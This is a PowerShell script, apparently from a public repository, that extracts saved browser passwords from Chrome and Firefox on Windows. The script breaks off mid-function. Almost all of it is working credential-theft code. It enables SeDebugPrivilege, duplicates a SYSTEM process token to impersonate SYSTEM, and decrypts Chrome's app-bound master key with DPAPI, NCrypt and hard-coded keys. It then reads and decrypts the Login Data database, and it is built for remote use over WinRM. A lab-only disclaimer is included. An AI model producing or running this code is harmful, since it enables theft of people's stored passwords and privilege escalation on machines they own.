# chrome_xtract_win.ps1
# =====================
# Browser Password Extractor for Windows (WinRM-friendly build)
# Supports Google Chrome and Mozilla Firefox
#
# Part of: https://github.com/mohanmg04/browser-data-extractor
# For authorized security research and laboratory environments only.
#
# Usage:
#   .\chrome_xtract_win.ps1                              <- show help
#   .\chrome_xtract_win.ps1 -Help                        <- show help
#   .\chrome_xtract_win.ps1 -Browser chrome
#   .\chrome_xtract_win.ps1 -Browser firefox
#   .\chrome_xtract_win.ps1 -Browser chrome  -Output passwords.json
#   .\chrome_xtract_win.ps1 -Browser firefox -Output passwords.csv
#   .\chrome_xtract_win.ps1 -Browser chrome  -VerboseMode -HideBanner
#   .\chrome_xtract_win.ps1 -Browser firefox -NoElevate   <- skip UAC (WinRM/SSH)
#   .\chrome_xtract_win.ps1 -Browser firefox -Use32Bit    <- force 32-bit PowerShell (SysWOW64)

param(
    [ValidateSet("chrome","firefox")]
    [string]$Browser     = "",
    [string]$Output      = "",
    [switch]$VerboseMode,
    [switch]$HideBanner,
    [switch]$NoElevate,
    [switch]$Use32Bit,
    [switch]$Help
)

# -- Enable ANSI colours for Windows PowerShell 5.1 ---------------------------
try {
    $hOut = (Add-Type -PassThru -Name '_Con' -MemberDefinition @'
        [DllImport("kernel32.dll")] public static extern IntPtr GetStdHandle(int n);
        [DllImport("kernel32.dll")] public static extern bool GetConsoleMode(IntPtr h, ref uint m);
        [DllImport("kernel32.dll")] public static extern bool SetConsoleMode(IntPtr h, uint m);
'@ -ErrorAction SilentlyContinue)::GetStdHandle(-11)
    $m = [uint32]0
    [_Con]::GetConsoleMode($hOut, [ref]$m) | Out-Null
    [_Con]::SetConsoleMode($hOut, $m -bor 4) | Out-Null
} catch {}

# -- Fix console encoding for non-ASCII passwords ------------------------------
try { [Console]::OutputEncoding = [System.Text.UTF8Encoding]::UTF8 } catch {}

# -- P/Invoke (only compile if not already in session) ------------------------
if (-not ([System.Management.Automation.PSTypeName]'CXW.K32').Type) {
    $cp = New-Object System.CodeDom.Compiler.CompilerParameters
    $cp.GenerateInMemory      = $true
    $cp.TreatWarningsAsErrors = $false
    Add-Type -Language CSharp -CompilerParameters $cp -TypeDefinition @"
using System;
using System.Text;
using System.Runtime.InteropServices;

namespace CXW {

public class K32 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentThread();
    [DllImport("kernel32.dll")]
    public static extern IntPtr LocalFree(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateToolhelp32Snapshot(uint flags, uint pid);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    public static extern bool SetDllDirectory(string p);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    public static extern IntPtr LoadLibrary(string p);
}

public class Adv32 {
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr proc, uint acc, ref IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenThreadToken(IntPtr thread, uint acc, bool self, ref IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr tok, uint acc, IntPtr attr, int il, int tt, ref IntPtr dup);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool RevertToSelf();
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool GetTokenInformation(IntPtr tok, int cls, IntPtr buf, uint len, ref uint needed);
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool ConvertSidToStringSid(IntPtr sid, ref IntPtr str);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr tok, bool dis, ref TP tp, uint len, IntPtr prev, IntPtr ret);
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LookupPrivilegeValue(string sys, string name, ref LUID luid);
    [StructLayout(LayoutKind.Sequential)] public struct LUID { public uint L; public int H; }
    [StructLayout(LayoutKind.Sequential)] public struct LA  { public LUID Luid; public uint Attr; }
    [StructLayout(LayoutKind.Sequential)] public struct TP  {
        public uint Count;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst=1)] public LA[] Privs;
    }
}

[StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
public struct PE32 {
    public uint  dwSize, cntUsage, th32ProcessID;
    public UIntPtr th32DefaultHeapID;
    public uint  th32ModuleID, cntThreads, th32ParentProcessID;
    public int   pcPriClassBase;
    public uint  dwFlags;
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst=260)]
    public string szExeFile;
}
public class TH32 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool Process32First(IntPtr snap, ref PE32 e);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool Process32Next(IntPtr snap, ref PE32 e);
}

public class Ncp {
    [DllImport("ncrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int NCryptOpenStorageProvider(ref IntPtr ph, string name, int flags);
    [DllImport("ncrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int NCryptOpenKey(IntPtr hp, ref IntPtr hk, string name, int spec, int flags);
    [DllImport("ncrypt.dll")]
    public static extern int NCryptDecrypt(IntPtr hk, byte[] pIn, int cIn, IntPtr pad, byte[] pOut, int cOut, ref int pcb, int flags);
    [DllImport("ncrypt.dll")]
    public static extern int NCryptFreeObject(IntPtr h);
}

public class Bcp {
    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int BCryptOpenAlgorithmProvider(ref IntPtr ph, string alg, string impl, int flags);
    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    public static extern int BCryptSetProperty(IntPtr h, string prop, byte[] val, int len, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptGenerateSymmetricKey(IntPtr ha, ref IntPtr hk, IntPtr obj, int oLen, byte[] sec, int sLen, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptDecrypt(IntPtr hk, byte[] pIn, int cIn, IntPtr pad, byte[] pIV, int cIV, byte[] pOut, int cOut, ref int pcb, int flags);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptDestroyKey(IntPtr hk);
    [DllImport("bcrypt.dll")]
    public static extern int BCryptCloseAlgorithmProvider(IntPtr h, int flags);
}

[StructLayout(LayoutKind.Sequential)]
public struct BAUTH {
    public int cbSize, dwInfoVersion;
    public IntPtr pbNonce; public int cbNonce;
    public IntPtr pbAuthData; public int cbAuthData;
    public IntPtr pbTag; public int cbTag;
    public IntPtr pbMacContext; public int cbMacContext;
    public int cbAAD; public long cbData; public int dwFlags;
}

[StructLayout(LayoutKind.Sequential)]
public struct SECITEM {
    public uint type;
    public IntPtr data;
    public uint len;
}

public class Nss {
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Ansi)]
    public static extern int NSS_Init(string configdir);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int NSS_Shutdown();
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int PK11SDR_Decrypt(ref SECITEM data, ref SECITEM result, IntPtr cx);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern void SECITEM_FreeItem(ref SECITEM item, int freeItem);
}

public class Sq3 {
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Ansi)]
    public static extern int sqlite3_open(string file, ref IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Ansi)]
    public static extern int sqlite3_prepare_v2(IntPtr db, string sql, int n, ref IntPtr stmt, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int sqlite3_step(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_text(IntPtr stmt, int col);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_blob(IntPtr stmt, int col);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int sqlite3_column_bytes(IntPtr stmt, int col);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int sqlite3_finalize(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int sqlite3_close(IntPtr db);

    public static string ColUtf8(IntPtr stmt, int col) {
        IntPtr ptr = sqlite3_column_text(stmt, col);
        if (ptr == IntPtr.Zero) return "";
        int len = 0;
        while (Marshal.ReadByte(ptr, len) != 0) len++;
        byte[] buf = new byte[len];
        Marshal.Copy(ptr, buf, 0, len);
        return Encoding.UTF8.GetString(buf);
    }
}

} // namespace CXW
"@
}

Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue

# =============================================================================
# Constants
# =============================================================================
$NCRYPT_SILENT  = 0x40
$SYSTEM_SID     = "S-1-5-18"

# Chrome App-Bound Encryption (v20) constants, selected by key-blob flag:
#   flag 1  : Chrome 127-132  -> built-in AES-256-GCM key
#   flag 2  : Chrome 133-136  -> built-in ChaCha20-Poly1305 key
#   flag 3  : Chrome 137-156  -> CNG "Google Chromekey1" + XOR key
#   flag 4  : Chrome 157+     -> CNG "Google Chromekey2" + XOR key
#   flag 98 : Edge/derived    -> CNG "Google Chromekey1" + XOR key
$FLAG1_AES_KEY = [byte[]]@(
    0xB3,0x1C,0x6E,0x24,0x1A,0xC8,0x46,0x72,
    0x8D,0xA9,0xC1,0xFA,0xC4,0x93,0x66,0x51,
    0xCF,0xFB,0x94,0x4D,0x14,0x3A,0xB8,0x16,
    0x27,0x6B,0xCC,0x6D,0xA0,0x28,0x47,0x87
)
$FLAG2_CHACHA_KEY = [byte[]]@(
    0xE9,0x8F,0x37,0xD7,0xF4,0xE1,0xFA,0x43,
    0x3D,0x19,0x30,0x4D,0xC2,0x25,0x80,0x42,
    0x09,0x0E,0x2D,0x1D,0x7E,0xEA,0x76,0x70,
    0xD4,0x1F,0x73,0x8D,0x08,0x72,0x96,0x60
)
$XOR_KEY_FLAG3 = [byte[]]@(
    0xCC,0xF8,0xA1,0xCE,0xC5,0x66,0x05,0xB8,
    0x51,0x75,0x52,0xBA,0x1A,0x2D,0x06,0x1C,
    0x03,0xA2,0x9E,0x90,0x27,0x4F,0xB2,0xFC,
    0xF5,0x9B,0xA4,0xB7,0x5C,0x39,0x23,0x90
)
$XOR_KEY_FLAG4 = [byte[]]@(
    0x20,0x8A,0x6D,0xA7,0x11,0x4A,0x44,0xE6,
    0xB4,0x63,0x11,0x4B,0xD9,0xDA,0x39,0x7E,
    0x93,0x9A,0xDE,0xFE,0xDB,0xF4,0x58,0x81,
    0x17,0x92,0x6B,0x0F,0x2C,0x50,0x31,0x58
)
$XOR_KEY = $XOR_KEY_FLAG3   # backwards-compatible alias
$CHROME_LS   = "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State"
$CHROME_UD   = "$env:LOCALAPPDATA\Google\Chrome\User Data"
$FF_DIR      = "$env:APPDATA\Mozilla\Firefox\Profiles"
$FF_INSTALLS = @(
    "$env:PROGRAMFILES\Mozilla Firefox",
    "${env:PROGRAMFILES(X86)}\Mozilla Firefox",
    "$env:SystemDrive\Program Files\Mozilla Firefox",
    "$env:SystemDrive\Program Files (x86)\Mozilla Firefox"
)

# =============================================================================
# Colour helpers  (char 27 = ESC, works on PS 5.1 and PS 7)
# =============================================================================
$E = [char]27
function ok($s)   { Write-Host "$E[92m[+]$E[0m $s" }
function err($s)  { Write-Host "$E[91m[-]$E[0m $s" }
function info($s) { Write-Host "$E[96m[*]$E[0m $s" }
function warn($s) { Write-Host "$E[93m[!]$E[0m $s" }
function vlog($s) { if ($VerboseMode) { Write-Host "$E[2m[*] $s$E[0m" } }
function head($s) { Write-Host "$E[95m$E[1m$s$E[0m" }

# =============================================================================
# Banner
# =============================================================================
$BANNER = "$E[96m" + @'
   _____ _                              _  __  ___           __
  / ___/| |_  _ __ ___   _ __ ___  ___| |/ /_/ _ \ __  __ / /_
 | |    | ' \| '__/ _ \ | '_ ` _ \/ _ \ | '__/ /_\ \\ \/ // __|
 | |___ | | || | | (_) || | | | | |  __/ | |  |  _  | >  < \__ \
  \____||_|_||_|  \___/ |_| |_| |_|\___|_|_|  |_| |_|/_/\_\ ___/
'@ + "$E[0m" + @"
  $E[2mBrowser Password Extractor  |  github.com/mohanmg04/browser-data-extractor$E[0m
  $E[93mFor authorized security research and laboratory environments only.$E[0m
"@

# =============================================================================
# Identity / privilege helpers
# =============================================================================
function Get-CurrentSid {
    $tok = [IntPtr]::Zero
    if (-not [CXW.Adv32]::OpenThreadToken([CXW.K32]::GetCurrentThread(), 0x0008, $true, [ref]$tok)) {
        [CXW.Adv32]::OpenProcessToken([CXW.K32]::GetCurrentProcess(), 0x0008, [ref]$tok) | Out-Null
    }
    if ($tok -eq [IntPtr]::Zero) { return "" }
    try {
        $n = [uint32]0
        [CXW.Adv32]::GetTokenInformation($tok, 1, [IntPtr]::Zero, 0, [ref]$n) | Out-Null
        $buf = [Runtime.InteropServices.Marshal]::AllocHGlobal([int]$n)
        [CXW.Adv32]::GetTokenInformation($tok, 1, $buf, $n, [ref]$n) | Out-Null
        $sidPtr = [Runtime.InteropServices.Marshal]::ReadIntPtr($buf)
        $sidStr = [IntPtr]::Zero
        [CXW.Adv32]::ConvertSidToStringSid($sidPtr, [ref]$sidStr) | Out-Null
        $val = [Runtime.InteropServices.Marshal]::PtrToStringUni($sidStr)
        [CXW.K32]::LocalFree($sidStr) | Out-Null
        [Runtime.InteropServices.Marshal]::FreeHGlobal($buf)
        return $val
    } finally { [CXW.K32]::CloseHandle($tok) | Out-Null }
}

function Test-IsSystem { return (Get-CurrentSid) -eq $SYSTEM_SID }
function Test-IsAdmin {
    try {
        $id = [Security.Principal.WindowsIdentity]::GetCurrent()
        return ([Security.Principal.WindowsPrincipal]$id).IsInRole(
            [Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch { return $false }
}

function Enable-Priv([string]$Name) {
    $tok = [IntPtr]::Zero
    if (-not [CXW.Adv32]::OpenProcessToken([CXW.K32]::GetCurrentProcess(), 0x0028, [ref]$tok)) { return }
    try {
        $luid = New-Object CXW.Adv32+LUID
        if (-not [CXW.Adv32]::LookupPrivilegeValue($null, $Name, [ref]$luid)) { return }
        $tp = New-Object CXW.Adv32+TP
        $tp.Count = 1; $tp.Privs = New-Object CXW.Adv32+LA[] 1
        $tp.Privs[0].Luid = $luid; $tp.Privs[0].Attr = 0x00000002
        [CXW.Adv32]::AdjustTokenPrivileges($tok, $false, [ref]$tp, 0, [IntPtr]::Zero, [IntPtr]::Zero) | Out-Null
    } finally { [CXW.K32]::CloseHandle($tok) | Out-Null }
}

function Get-WinlogonPid {
    # Prefer services.exe / svchost.exe (non-PPL SYSTEM processes) over winlogon.exe
    $candidates = @("services.exe", "svchost.exe", "winlogon.exe")
    foreach ($cand in $candidates) {
        $snap = [CXW.K32]::CreateToolhelp32Snapshot(0x00000002, 0)
        if ($snap -eq [IntPtr]::new(-1)) { continue }
        try {
            $e = New-Object CXW.PE32; $e.dwSize = [Runtime.InteropServices.Marshal]::SizeOf($e)
            if ([CXW.TH32]::Process32First($snap, [ref]$e)) {
                do { if ($e.szExeFile -ieq $cand) { return [int]$e.th32ProcessID } }
                while ([CXW.TH32]::Process32Next($snap, [ref]$e))
            }
        } finally { [CXW.K32]::CloseHandle($snap) | Out-Null }
    }
    return 0
}

function Invoke-ImpersonateSystem {
    if (Test-IsSystem) { vlog "Already SYSTEM"; return $true }
    Enable-Priv "SeDebugPrivilege"
    $sysPid = Get-WinlogonPid
    if (-not $sysPid) { err "No accessible SYSTEM process found"; return $false }
    vlog "SYSTEM process PID -> $sysPid"
    $ph = [CXW.K32]::OpenProcess(0x1000, $false, $sysPid)
    if ($ph -eq [IntPtr]::Zero) { err "OpenProcess failed"; return $false }
    $tok = [IntPtr]::Zero; $dup = [IntPtr]::Zero
    try {
        if (-not [CXW.Adv32]::OpenProcessToken($ph, 0x000E, [ref]$tok)) { err "OpenProcessToken failed"; return $false }
        if (-not [CXW.Adv32]::DuplicateTokenEx($tok, 0x02000000, [IntPtr]::Zero, 2, 1, [ref]$dup)) { err "DuplicateTokenEx failed"; return $false }
        if (-not [CXW.Adv32]::ImpersonateLoggedOnUser($dup)) { err "ImpersonateLoggedOnUser failed"; return $false }
        if (Test-IsSystem) { vlog "Impersonated SYSTEM"; return $true }
        err "Impersonation check failed"; return $false
    } finally {
        if ($dup -ne [IntPtr]::Zero) { [CXW.K32]::CloseHandle($dup) | Out-Null }
        if ($tok -ne [IntPtr]::Zero) { [CXW.K32]::CloseHandle($tok) | Out-Null }
        [CXW.K32]::CloseHandle($ph) | Out-Null
    }
}

# =============================================================================
# Crypto helpers
# =============================================================================
function XorBytes([byte[]]$A, [byte[]]$B) {
    $r = New-Object byte[] $A.Length
    for ($i = 0; $i -lt $A.Length; $i++) { $r[$i] = $A[$i] -bxor $B[$i] }
    return ,$r
}

function AesGcmDecrypt([byte[]]$Key, [byte[]]$IV, [byte[]]$CT, [byte[]]$Tag) {
    $ah = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [CXW.Bcp]::BCryptOpenAlgorithmProvider([ref]$ah, "AES", $null, 0)
    if ($st -ne 0) { throw "BCryptOpenAlgorithmProvider: 0x$($st.ToString('X8'))" }
    $cm = [Text.Encoding]::Unicode.GetBytes("ChainingModeGCM`0")
    $st = [CXW.Bcp]::BCryptSetProperty($ah, "ChainingMode", $cm, $cm.Length, 0)
    if ($st -ne 0) { throw "BCryptSetProperty: 0x$($st.ToString('X8'))" }
    $st = [CXW.Bcp]::BCryptGenerateSymmetricKey($ah, [ref]$kh, [IntPtr]::Zero, 0, $Key, $Key.Length, 0)
    if ($st -ne 0) { throw "BCryptGenerateSymmetricKey: 0x$($st.ToString('X8'))" }
    $nPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($IV.Length)
    $tPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($Tag.Length)
    [Runtime.InteropServices.Marshal]::Copy($IV,  0, $nPtr, $IV.Length)
    [Runtime.InteropServices.Marshal]::Copy($Tag, 0, $tPtr, $Tag.Length)
    $ai = New-Object CXW.BAUTH
    $ai.cbSize = [Runtime.InteropServices.Marshal]::SizeOf($ai); $ai.dwInfoVersion = 1
    $ai.pbNonce = $nPtr; $ai.cbNonce = $IV.Length
    $ai.pbTag   = $tPtr; $ai.cbTag   = $Tag.Length
    $aiPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal([Runtime.InteropServices.Marshal]::SizeOf($ai))
    [Runtime.InteropServices.Marshal]::StructureToPtr($ai, $aiPtr, $false)
    $plain = New-Object byte[] $CT.Length; $sz = 0
    $st = [CXW.Bcp]::BCryptDecrypt($kh, $CT, $CT.Length, $aiPtr, $null, 0, $plain, $plain.Length, [ref]$sz, 0)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($nPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($tPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($aiPtr)
    [CXW.Bcp]::BCryptDestroyKey($kh) | Out-Null
    [CXW.Bcp]::BCryptCloseAlgorithmProvider($ah, 0) | Out-Null
    if ($st -ne 0) { throw "AES-GCM decrypt failed: 0x$($st.ToString('X8'))" }
    return ,$plain[0..($sz-1)]
}

function ChaCha20Poly1305Decrypt([byte[]]$Key, [byte[]]$IV, [byte[]]$CT, [byte[]]$Tag) {
    $ah = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [CXW.Bcp]::BCryptOpenAlgorithmProvider([ref]$ah, "CHACHA20_POLY1305", $null, 0)
    if ($st -ne 0) { throw "BCryptOpenAlgorithmProvider(CHACHA20_POLY1305): 0x$($st.ToString('X8'))" }
    $st = [CXW.Bcp]::BCryptGenerateSymmetricKey($ah, [ref]$kh, [IntPtr]::Zero, 0, $Key, $Key.Length, 0)
    if ($st -ne 0) { throw "BCryptGenerateSymmetricKey: 0x$($st.ToString('X8'))" }
    $nPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($IV.Length)
    $tPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal($Tag.Length)
    [Runtime.InteropServices.Marshal]::Copy($IV,  0, $nPtr, $IV.Length)
    [Runtime.InteropServices.Marshal]::Copy($Tag, 0, $tPtr, $Tag.Length)
    $ai = New-Object CXW.BAUTH
    $ai.cbSize = [Runtime.InteropServices.Marshal]::SizeOf($ai); $ai.dwInfoVersion = 1
    $ai.pbNonce = $nPtr; $ai.cbNonce = $IV.Length
    $ai.pbTag   = $tPtr; $ai.cbTag   = $Tag.Length
    $aiPtr = [Runtime.InteropServices.Marshal]::AllocHGlobal([Runtime.InteropServices.Marshal]::SizeOf($ai))
    [Runtime.InteropServices.Marshal]::StructureToPtr($ai, $aiPtr, $false)
    $plain = New-Object byte[] $CT.Length; $sz = 0
    $st = [CXW.Bcp]::BCryptDecrypt($kh, $CT, $CT.Length, $aiPtr, $null, 0, $plain, $plain.Length, [ref]$sz, 0)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($nPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($tPtr)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($aiPtr)
    [CXW.Bcp]::BCryptDestroyKey($kh) | Out-Null
    [CXW.Bcp]::BCryptCloseAlgorithmProvider($ah, 0) | Out-Null
    if ($st -ne 0) { throw "ChaCha20-Poly1305 decrypt failed: 0x$($st.ToString('X8'))" }
    return ,$plain[0..($sz-1)]
}

function NCryptDecryptData([byte[]]$Data, [string]$KeyName = "Google Chromekey1") {
    $ph = [IntPtr]::Zero; $kh = [IntPtr]::Zero
    $st = [CXW.Ncp]::NCryptOpenStorageProvider([ref]$ph, "Microsoft Software Key Storage Provider", 0)
    if ($st -ne 0) { throw "NCryptOpenStorageProvider: 0x$($st.ToString('X8'))" }
    $st = [CXW.Ncp]::NCryptOpenKey($ph, [ref]$kh, $KeyName, 0, 0)
    if ($st -ne 0) { throw "NCryptOpenKey($KeyName): 0x$($st.ToString('X8'))" }
    $sz = 0
    [CXW.Ncp]::NCryptDecrypt($kh, $Data, $Data.Length, [IntPtr]::Zero, $null, 0, [ref]$sz, $NCRYPT_SILENT) | Out-Null
    $out = New-Object byte[] $sz
    $st  = [CXW.Ncp]::NCryptDecrypt($kh, $Data, $Data.Length, [IntPtr]::Zero, $out, $sz, [ref]$sz, $NCRYPT_SILENT)
    if ($st -ne 0) { throw "NCryptDecrypt: 0x$($st.ToString('X8'))" }
    [CXW.Ncp]::NCryptFreeObject($kh) | Out-Null
    [CXW.Ncp]::NCryptFreeObject($ph) | Out-Null
    return ,$out[0..($sz-1)]
}

function Invoke-DpapiUnprotect([byte[]]$Data) {
    return [System.Security.Cryptography.ProtectedData]::Unprotect(
        $Data, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
}

function ParseKeyBlob([byte[]]$Data) {
    $off = 0
    $hLen = [BitConverter]::ToInt32($Data, $off); $off += 4; $off += $hLen
    $off += 4  # content length
    $flag = $Data[$off]; $off++
    $r = @{ Flag=$flag; Iv=$null; CT=$null; Tag=$null; EncAesKey=$null; Raw=$Data }
    if ($flag -in @(1,2)) {
        $r.Iv  = $Data[$off..($off+11)]; $off += 12
        $r.CT  = $Data[$off..($off+31)]; $off += 32
        $r.Tag = $Data[$off..($off+15)]
    } elseif ($flag -in @(3,4,98)) {
        $r.EncAesKey = $Data[$off..($off+31)]; $off += 32
        $r.Iv        = $Data[$off..($off+11)]; $off += 12
        $r.CT        = $Data[$off..($off+31)]; $off += 32
        $r.Tag       = $Data[$off..($off+15)]
    } else { throw "Unsupported blob flag: $flag" }
    return $r
}

# =============================================================================
# Chrome master key
# =============================================================================
function Get-ChromeMasterKey {
    $ls = Get-Content $CHROME_LS -Raw | ConvertFrom-Json
    $oc = $ls.os_crypt
    $v20 = $null -ne $oc.app_bound_encrypted_key
    vlog "Blob type: $(if ($v20) { 'v20 (ABE)' } else { 'v10 (DPAPI)' })"

    if ($v20) {
        $appEnc = [Convert]::FromBase64String($oc.app_bound_encrypted_key)
        if ([Text.Encoding]::ASCII.GetString($appEnc[0..3]) -ne "APPB") { throw "Invalid APPB header" }
        $blob = $appEnc[4..($appEnc.Length-1)]

        vlog "SYSTEM impersonation for DPAPI round 1..."
        if (-not (Invoke-ImpersonateSystem)) { throw "SYSTEM impersonation failed (round 1)" }
        try {
            vlog "DPAPI round 1..."
            $r1 = Invoke-DpapiUnprotect $blob; vlog "Round 1 OK ($($r1.Length) bytes)"
        } finally { [CXW.Adv32]::RevertToSelf() | Out-Null }

        vlog "DPAPI round 2 (current user)..."
        $r2 = Invoke-DpapiUnprotect $r1
        vlog "Round 2 OK ($($r2.Length) bytes)"

        $parsed = ParseKeyBlob -Data $r2
        $flag   = [int]$parsed.Flag
        vlog "Key blob flag: $flag"

        if ($flag -eq 1) {
            # Chrome 127-132: built-in AES-256-GCM key
            vlog "Decrypting with built-in AES key (flag 1)..."
            $mk = AesGcmDecrypt -Key $FLAG1_AES_KEY -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
        } elseif ($flag -eq 2) {
            # Chrome 133-136: built-in ChaCha20-Poly1305 key
            vlog "Decrypting with built-in ChaCha20 key (flag 2)..."
            $mk = ChaCha20Poly1305Decrypt -Key $FLAG2_CHACHA_KEY -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
        } else {
            # flag 3  (Chrome 137-156) -> Google Chromekey1 + XOR_KEY_FLAG3
            # flag 4  (Chrome 157+)     -> Google Chromekey2 + XOR_KEY_FLAG4
            # flag 98 (Edge/derived)    -> Google Chromekey1 + XOR_KEY_FLAG3
            switch ($flag) {
                3       { $keyName = "Google Chromekey1"; $xorKey = $XOR_KEY_FLAG3 }
                4       { $keyName = "Google Chromekey2"; $xorKey = $XOR_KEY_FLAG4 }
                98      { $keyName = "Google Chromekey1"; $xorKey = $XOR_KEY_FLAG3 }
                default { throw "Unsupported blob flag: $flag" }
            }
            vlog "SYSTEM impersonation for NCrypt ($keyName)..."
            if (-not (Invoke-ImpersonateSystem)) { throw "SYSTEM impersonation failed (NCrypt)" }
            try {
                vlog "NCrypt decrypt using $keyName..."
                $rawAes   = NCryptDecryptData -Data $parsed.EncAesKey -KeyName $keyName
                $finalKey = XorBytes -A $rawAes -B $xorKey
                $mk       = AesGcmDecrypt -Key $finalKey -IV $parsed.Iv -CT $parsed.CT -Tag $parsed.Tag
                vlog "Master key decrypted"
            } finally { [CXW.Adv32]::RevertToSelf() | Out-Null }
        }

    } else {
        $enc = [Convert]::FromBase64String($oc.encrypted_key)
        $enc = $enc[5..($enc.Length-1)]
        $mk  = Invoke-DpapiUnprotect $enc
    }
    return ,$mk
}

# =============================================================================
# Chrome: read Login Data via winsqlite3.dll
# =============================================================================
function Read-LoginData([string]$DbPath) {
    $tmp = [IO.Path]::GetTempFileName() + ".db"
    try { Copy-Item $DbPath $tmp -Force -EA Stop }
    catch { err "Cannot copy Login Data: $_"; return @() }

    $db = [IntPtr]::Zero; $stmt = [IntPtr]::Zero; $rows = @()
    try {
        if ([CXW.Sq3]::sqlite3_open($tmp, [ref]$db) -ne 0) {
            err "sqlite3_open failed (winsqlite3.dll)"; return @()
        }
        $sql = "SELECT signon_realm, origin_url, username_value, password_value FROM logins"
        if ([CXW.Sq3]::sqlite3_prepare_v2($db, $sql, -1, [ref]$stmt, [IntPtr]::Zero) -ne 0) {
            err "sqlite3_prepare_v2 failed"; return @()
        }
        while ([CXW.Sq3]::sqlite3_step($stmt) -eq 100) {
            $url  = [CXW.Sq3]::ColUtf8($stmt, 0)
            $url2 = [CXW.Sq3]::ColUtf8($stmt, 1)
            $user = [CXW.Sq3]::ColUtf8($stmt, 2)
            $bPtr = [CXW.Sq3]::sqlite3_column_blob($stmt, 3)
            $bLen = [CXW.Sq3]::sqlite3_column_bytes($stmt, 3)
            $blob = if ($bPtr -ne [IntPtr]::Zero -and $bLen -gt 0) {
                $b = New-Object byte[] $bLen
                [Runtime.InteropServices.Marshal]::Copy($bPtr, $b, 0, $bLen); ,$b
            } else { ,[byte[]]@() }
            $target = if ($url) { $url } else { $url2 }
            if ($target) { $rows += ,@{ URL=$target; Username=$user; Blob=$blob } }
        }
    } finally {
        if ($stmt -ne [IntPtr]::Zero) { [CXW.Sq3]::sqlite3_finalize($stmt) | Out-Null }
        if ($db   -ne [IntPtr]::Zero) { [CXW.Sq3]::sqlite3_close($db)      | Out-Null }
        Start-Sleep -Milliseconds 150
        Remove-Item $tmp -Force -EA SilentlyContinue
    }
    return $rows
}

function Decrypt-ChromeBlob([byte[]]$Raw, [byte[]]$MK) {
    if ($Raw.Length -lt 15) { return $null }
    $pfx = [Text.Encoding]::ASCII.GetString($Raw[0..2])
    if ($pfx -notin @("v10","v20")) { return $null }
    $body = $Raw[3..($Raw.Length-1)]
    $iv = $body[0..11]; $ct = $body[12..($body.Length-17)]; $tag = $body[($body.Length-16)..($body.Length-1)]
    try { return [Text.Encoding]::UTF8.GetString((AesGcmDecrypt -Key $MK -IV $iv -CT $ct -Tag $tag)) }
